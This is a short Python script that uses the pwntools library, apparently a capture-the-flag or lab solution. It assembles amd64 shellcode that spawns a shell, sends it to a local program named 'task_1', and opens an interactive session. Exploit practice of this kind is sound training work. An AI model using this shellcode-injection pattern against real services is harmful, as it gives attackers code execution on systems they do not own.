from pwn import *
context.arch = 'amd64'
shellcode = asm(shellcraft.sh())
p = process('./task_1')
p.sendline(shellcode)
p.interactive()